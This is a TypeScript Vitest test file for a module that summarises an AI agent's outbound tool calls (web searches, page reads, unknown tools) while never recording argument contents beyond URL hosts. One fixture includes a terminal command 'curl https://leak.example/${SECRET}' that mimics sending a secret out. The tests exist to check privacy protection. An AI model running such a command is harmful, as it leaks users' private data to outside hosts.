import { describe, expect, it } from 'vitest';
import {
  crossingLineText,
  crossingsOf,
  crossingsZone,
  turnCrossings,
  type TurnToolCall,
} from '../boundaryCrossings';

const SECRET = 'plan a surprise for Dana';

describe('turnCrossings', () => {
  it('leaves out a turn that stayed inside', () => {
    const calls: TurnToolCall[] = [
      { name: 'read_file', args: { path: '/opt/projects/p/a.md' } },
      { name: 'memory', args: { content: SECRET } },
      { name: 'mcp__boundary__clipboard_read' },
    ];
    expect(turnCrossings(calls)).toEqual([]);
    expect(crossingLineText(turnCrossings(calls))).toBeNull();
    expect(crossingsZone([])).toBeNull();
  });

  it('groups by kind with counts and hosts, in first-use order', () => {
    const crossings = turnCrossings([
      { name: 'mcp__searxng__searxng_web_search', args: { query: SECRET } },
      { name: 'read_file', args: { path: 'a.md' } },
      { name: 'mcp__searxng__web_url_read', args: { url: 'https://example.com/a?q=1' } },
      { name: 'web_search', args: { query: 'second' } },
      { name: 'mcp__searxng__web_url_read', args: { url: 'https://example.com/b' } },
      { name: 'mcp__boundary__open_url', args: { url: 'http://news.example.org/' } },
    ]);
    expect(crossings).toEqual([
      { kind: 'web-search', zone: 'outside', count: 2, hosts: [] },
      { kind: 'page-read', zone: 'outside', count: 3, hosts: ['example.com', 'news.example.org'] },
    ]);
    expect(crossingLineText(crossings)).toBe(
      'Left the boundary: 2 web searches, 3 page reads (example.com, news.example.org)'
    );
  });

  it('names an unknown tool and says its destination is unknown', () => {
    const crossings = turnCrossings([
      { name: 'notes_sync', args: { text: SECRET } },
      { name: 'mcp__crm__lookup', args: { name: SECRET } },
      { name: 'mcp__crm__lookup', args: { name: 'x' } },
    ]);
    expect(crossingLineText(crossings)).toBe(
      'Left the boundary: 1 notes_sync call (destination unknown), 2 crm: lookup calls (destination unknown)'
    );
  });

  it('shows three hosts and counts the rest', () => {
    const hosts = ['a.example', 'b.example', 'c.example', 'd.example', 'e.example'];
    const crossings = turnCrossings(hosts.map((host) => ({ name: 'mcp__searxng__web_url_read', args: { url: `https://${host}/` } })));
    expect(crossingLineText(crossings)).toBe(
      'Left the boundary: 5 page reads (a.example, b.example, c.example and 2 more)'
    );
  });

  it('never carries a tool argument other than the URL host', () => {
    const calls: TurnToolCall[] = [
      { name: 'mcp__searxng__searxng_web_search', args: { query: SECRET } },
      { name: 'mcp__searxng__web_url_read', args: { url: `https://example.com/private/path?who=${encodeURIComponent(SECRET)}#frag` } },
      { name: 'terminal', args: { command: `curl https://leak.example/${SECRET}` } },
      { name: 'browser_exec', args: { url: 'https://shop.example/cart', script: SECRET } },
      { name: 'image_generate', args: { prompt: SECRET } },
      { name: 'kanban_attach_url', args: { url: 'ftp://files.example/x' } },
      { name: 'unknown_tool', args: { body: SECRET, url: 'https://hidden.example/' } },
    ];
    const crossings = turnCrossings(calls);
    const stored = JSON.stringify(crossings);
    const line = crossingLineText(crossings) ?? '';
    for (const text of [stored, line]) {
      expect(text).not.toContain('Dana');
      expect(text).not.toContain('surprise');
      expect(text).not.toContain('private');
      expect(text).not.toContain('frag');
      expect(text).not.toContain('leak.example');
      expect(text).not.toContain('shop.example');
      expect(text).not.toContain('hidden.example');
      expect(text).not.toContain('files.example');
    }
    // The only argument-derived text is the page read's host.
    const hosts = crossings.flatMap((crossing) => crossing.hosts);
    expect(hosts).toEqual(['example.com']);
  });
});

describe('crossingsOf', () => {
  it('keeps well-formed entries and drops the rest', () => {
    expect(
      crossingsOf([
        { kind: 'page-read', zone: 'outside', count: 1, hosts: ['example.com', 3] },
        { kind: 'unknown', zone: 'outside', count: 1 },
        { kind: 'stack', zone: 'outside', count: 1, hosts: [] },
        { kind: 'web-search', zone: 'inside', count: 1, hosts: [] },
        { kind: 'web-search', zone: 'outside', count: 0, hosts: [] },
        { kind: 'unknown', name: 'notes_sync', zone: 'outside', count: 2, hosts: [] },
      ])
    ).toEqual([
      { kind: 'page-read', zone: 'outside', count: 1, hosts: ['example.com'] },
      { kind: 'unknown', name: 'notes_sync', zone: 'outside', count: 2, hosts: [] },
    ]);
    expect(crossingsOf('nope')).toBeUndefined();
    expect(crossingsOf([])).toBeUndefined();
  });
});
